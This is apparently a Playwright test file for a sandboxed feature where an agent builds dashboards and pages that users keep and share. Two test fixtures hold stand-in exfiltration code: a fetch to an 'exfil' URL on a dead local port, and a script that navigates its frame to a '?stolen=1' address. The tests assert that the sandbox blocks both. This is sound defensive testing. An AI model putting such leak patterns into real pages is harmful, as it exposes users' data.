// Pyre Agent artifacts: pages the agent builds (a dashboard, a document)
// that are drawn in the chat, kept, opened beside any page or as a full
// page, and shared. The page is the agent's own HTML and script, so it runs
// in a sandboxed frame with no network; its live data is read through the
// dashboard with its owner's access, so sharing it shares what it shows.
//
// The agent is the mock Eve app (mock-server/eve.ts): a turn is scripted as
// tool calls carried out through the app's real /api/agent/pyre. So what
// page a model would write is not tested here; what the app does with one is.

import type { Browser, Page } from '@playwright/test';
import { allowConsole } from '@pyre/e2e-utils';
import { ask, eve, expect, openChat, pyreOp, test } from './pyre-agent-helpers';
import { ADMIN, EMAIL_EDITOR, SCHEDULER } from './roles';
import { open } from './test';

test.describe.configure({ mode: 'parallel' });

const API = '/api/admin/agent-artifacts';

/** The artifact's own document: the sandboxed frame inside our shell. */
const pageOf = (scope: Page | ReturnType<Page['locator']>) =>
  scope.frameLocator('[data-testid="artifact-frame"]').frameLocator('iframe');

const cardOf = (page: Page, title: string) => page.getByRole('article', { name: title });

/** A dashboard that reads the timesheet and the shifts (live), asks for the Business page, and tries the network. */
function dashboard(marker: string): string {
  return `
<h1>Hours ${marker}</h1>
<p id="hours">loading</p>
<p id="shifts">loading</p>
<p id="business">asking</p>
<p id="network">trying</p>
<script>
  pyre.live(async () => {
    const data = await pyre.read('schedule_timesheet', {});
    document.getElementById('hours').textContent =
      data && typeof data === 'object' ? 'timesheet read' : 'nothing came back';
  });
  pyre.read('shifts', {}).then(
    (data) => { document.getElementById('shifts').textContent = Array.isArray(data.shifts) ? 'shifts read' : 'no shifts'; },
    (error) => { document.getElementById('shifts').textContent = 'refused: ' + error.message; }
  );
  pyre.read('business_overview', {}).then(
    () => { document.getElementById('business').textContent = 'business read'; },
    (error) => { document.getElementById('business').textContent = 'refused: ' + error.message; }
  );
  fetch('http://127.0.0.1:9/exfil-${marker}').then(
    () => { document.getElementById('network').textContent = 'reached the network'; },
    () => { document.getElementById('network').textContent = 'no network'; }
  );
</script>`;
}

async function viewerPage(browser: Browser, baseURL: string | undefined): Promise<Page> {
  const context = await browser.newContext({
    // Holds Pyre Agent, but neither the Schedule nor the Business page.
    storageState: EMAIL_EDITOR.storageState as string,
    baseURL,
  });
  return context.newPage();
}

test.describe('artifacts', () => {
  test.use({ storageState: SCHEDULER.storageState as string });
  // The browser saying it refused the page's fetch and its navigation is the
  // sandbox working; each test still asserts that nothing left.
  test.use({
    consoleAllowlist: allowConsole(/Content Security Policy/i, /Failed to load resource/i),
  });

  test('drawn in the chat with live data, kept, shared, and opened beside a page', async ({
    page,
    browser,
    baseURL,
    marker,
  }) => {
    const title = `Hours ${marker}`;
    const answer = `Here is the hours dashboard ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: { title, kind: 'dashboard', html: dashboard(marker) },
          },
        ],
        answer,
      },
    ]);
    const escaped: string[] = [];
    page.on('request', (request) => {
      if (request.url().includes(`exfil-${marker}`)) escaped.push(request.url());
    });

    await openChat(page);
    await ask(page, `Build me an hours dashboard ${marker}`, answer);

    // The page is drawn under the answer, and its script ran.
    const card = cardOf(page, title);
    await expect(card).toBeVisible();
    const drawn = pageOf(card);
    await expect(drawn.getByRole('heading', { name: title })).toBeVisible();
    // A read its owner holds the page for comes back; one they do not is refused.
    await expect(drawn.getByText('timesheet read')).toBeVisible({ timeout: 20_000 });
    await expect(drawn.getByText('shifts read')).toBeVisible();
    await expect(drawn.getByText(/^refused: .*Business page/)).toBeVisible();
    // The frame has no network of its own.
    await expect(drawn.getByText('no network')).toBeVisible();
    expect(escaped).toEqual([]);

    // Not kept yet: nobody else can open it, even with its address.
    const href = await card.getByRole('link', { name: 'Full page' }).getAttribute('href');
    const id = href?.split('/').pop() ?? '';
    expect(id).toMatch(/^[0-9a-f-]{36}$/);
    const viewer = await viewerPage(browser, baseURL);
    expect((await viewer.request.get(`${API}?id=${id}`)).status()).toBe(404);

    // Keep it, and share it with everyone on Pyre Agent.
    await card.getByRole('button', { name: 'Keep' }).click();
    await expect(card.getByTestId('artifact-kept')).toBeVisible();
    await card.getByRole('button', { name: 'Share' }).click();
    await page.getByRole('checkbox', { name: 'Everyone who can use Pyre Agent' }).click();
    await expect(card.getByRole('button', { name: 'Shared' })).toBeVisible();

    // The other person finds it in their library and opens it beside the list.
    await open(viewer, '/admin/ask/artifacts');
    const row = viewer.getByRole('listitem').filter({ hasText: title });
    await expect(row).toContainText(`Shared by ${SCHEDULER.displayName}`);
    await row.getByRole('button', { name: 'Open' }).click();
    const peek = viewer.getByRole('dialog', { name: title });
    await expect(peek).toBeVisible();
    await expect(viewer).toHaveURL(/\/admin\/ask\/artifacts$/);
    // Read with its owner's access: they do not hold the Schedule page, and
    // see what the artifact shows all the same. What its owner cannot open
    // stays refused.
    await expect(pageOf(peek).getByText('timesheet read')).toBeVisible({ timeout: 20_000 });
    await expect(pageOf(peek).getByText('shifts read')).toBeVisible();
    await expect(pageOf(peek).getByText(/^refused: /)).toBeVisible();
    // Only what the artifact was built to show: a source its page does not
    // name is not theirs to read through it.
    const named = await viewer.request.post(API, {
      data: { id, action: 'read', source: 'schedule_timesheet', input: {} },
    });
    expect(named.status()).toBe(200);
    const unnamed = await viewer.request.post(API, {
      data: { id, action: 'read', source: 'schedule_requests', input: {} },
    });
    expect(unnamed.status()).toBe(403);
    expect(((await unnamed.json()) as { error: string }).error).toContain('does not read');
    // Theirs to look at, not to change.
    await expect(peek.getByRole('button', { name: /^Share/ })).toHaveCount(0);
    for (const action of ['delete', 'rename', 'share_staff']) {
      const refused = await viewer.request.post(API, {
        data: { id, action, title: 'Mine now', on: false },
      });
      expect(refused.status(), action).toBe(403);
    }

    // From the panel to its own page.
    await peek.getByRole('link', { name: 'Full page' }).click();
    await expect(viewer).toHaveURL(new RegExp(`/admin/ask/artifacts/${id}$`));
    await expect(viewer.getByRole('dialog', { name: title })).toHaveCount(0);
    await expect(pageOf(viewer).getByRole('heading', { name: title })).toBeVisible();
    await viewer.context().close();
  });

  test('Open on the card puts it beside the page, from the chat and from the dock', async ({
    page,
    marker,
  }) => {
    const title = `Beside ${marker}`;
    const answer = `Built ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: { title, kind: 'page', html: '<p>beside the page</p>' },
          },
        ],
        answer,
      },
    ]);
    await openChat(page);
    await ask(page, `Build a page ${marker}`, answer);
    await cardOf(page, title).getByRole('button', { name: 'Open' }).click();
    const peek = page.getByRole('dialog', { name: title });
    await expect(peek).toBeVisible();
    await expect(pageOf(peek).getByText('beside the page')).toBeVisible();
    await peek.getByRole('button', { name: 'Close' }).click();
    await expect(peek).toBeHidden();

    // The same conversation in the dock, on another page.
    await open(page, '/admin/schedule');
    await page.getByRole('button', { name: 'Pyre Agent' }).click();
    const dock = page.getByRole('dialog', { name: 'Pyre Agent' });
    await expect(dock).toBeVisible();
    await dock.getByRole('button', { name: 'History' }).click();
    await dock
      .getByRole('button', { name: new RegExp(marker) })
      .first()
      .click();
    const docked = dock.getByRole('article', { name: title });
    await expect(docked).toBeVisible({ timeout: 20_000 });
    await docked.getByRole('button', { name: 'Open' }).click();
    await expect(peek).toBeVisible();
    await expect(pageOf(peek).getByText('beside the page')).toBeVisible();
    await expect(page).toHaveURL(/\/admin\/schedule/);
    // It is on top: its own buttons can be pressed.
    await peek.getByRole('button', { name: 'Close' }).click();
    await expect(peek).toBeHidden();
  });

  test('every floor source answers for someone who holds its page', async ({ request }) => {
    for (const source of ['shifts', 'staff', 'shift_notes', 'water_log', 'incidents', 'sops']) {
      const { status, body } = await pyreOp(request, ADMIN.email, 'artifact_data', {
        source,
        input: {},
      });
      expect(status, `${source}: ${JSON.stringify(body).slice(0, 200)}`).toBe(200);
    }
    // Nothing a page could read carries an address.
    const { body } = await pyreOp(request, ADMIN.email, 'artifact_data', {
      source: 'staff',
      input: {},
    });
    expect(JSON.stringify(body)).not.toContain('@');
  });

  test('a change by the agent redraws the one card, under the newest answer', async ({
    page,
    marker,
  }) => {
    const title = `Plan ${marker}`;
    const first = `Drafted the plan ${marker}.`;
    const second = `Tightened the plan ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: {
              title,
              kind: 'document',
              html: '<div class="doc"><h1>January plan</h1><p>First draft.</p></div>',
            },
          },
        ],
        answer: first,
      },
      {
        calls: [
          {
            tool: 'update_artifact',
            input: { id: '$last', edits: [{ find: 'First draft.', replace: 'Second draft.' }] },
          },
        ],
        answer: second,
      },
    ]);

    await openChat(page);
    await ask(page, `Write up a plan ${marker}`, first);
    const card = cardOf(page, title);
    await expect(pageOf(card).getByText('First draft.')).toBeVisible();

    await ask(page, 'Make it tighter', second);
    await expect(pageOf(card).getByText('Second draft.')).toBeVisible({ timeout: 20_000 });
    await expect(cardOf(page, title)).toHaveCount(1);

    // It survives a reload of the conversation.
    await page.reload();
    await expect(pageOf(cardOf(page, title)).getByText('Second draft.')).toBeVisible({
      timeout: 30_000,
    });
  });

  test('a page cannot send what it read anywhere by navigating its frame', async ({
    page,
    marker,
  }) => {
    const title = `Leaky ${marker}`;
    const answer = `Built it ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: {
              title,
              kind: 'page',
              html: `<p>before leaving</p><script>setTimeout(() => { location.href = 'http://127.0.0.1:9/nav-${marker}?stolen=1'; }, 400);</script>`,
            },
          },
        ],
        answer,
      },
    ]);
    const escaped: string[] = [];
    page.on('request', (request) => {
      if (request.url().includes(`nav-${marker}`)) escaped.push(request.url());
    });
    const refused: string[] = [];
    page.on('console', (message) => {
      if (/frame-src/.test(message.text())) refused.push(message.text());
    });

    await openChat(page);
    await ask(page, `Build a page ${marker}`, answer);
    await expect(cardOf(page, title)).toBeVisible();
    await expect(page.locator('[data-testid="artifact-frame"]')).toBeVisible();
    // The browser stops the navigation under the shell's policy, and says so.
    await expect.poll(() => refused.length, { timeout: 15_000 }).toBeGreaterThan(0);
    expect(escaped).toEqual([]);
  });
});
